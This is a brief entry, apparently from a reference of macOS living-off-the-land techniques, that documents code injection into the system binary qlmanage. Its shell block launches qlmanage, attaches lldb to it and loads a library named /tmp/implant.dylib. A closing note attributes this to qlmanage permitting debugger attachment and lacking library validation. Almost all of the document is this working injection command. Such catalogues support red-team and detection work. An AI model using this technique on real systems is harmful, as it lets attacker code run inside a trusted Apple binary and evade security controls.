# /System/Library/Frameworks/QuickLook.framework/Versions/A/Resources/qlmanage.app/Contents/MacOS/qlmanage

```sh
/System/Library/Frameworks/QuickLook.framework/Versions/A/Resources/qlmanage.app/Contents/MacOS/qlmanage -p /System/Library/CoreServices/SystemVersion.plist &
pid=$!
/bin/sleep 1
/System/Volumes/Data/Library/Developer/CommandLineTools/usr/bin/lldb -b -p "$pid" -o 'process load /tmp/implant.dylib' -o detach -o quit
```

> The target process must remain alive. This works because `qlmanage` permits
> debugger attachment and has library validation disabled.
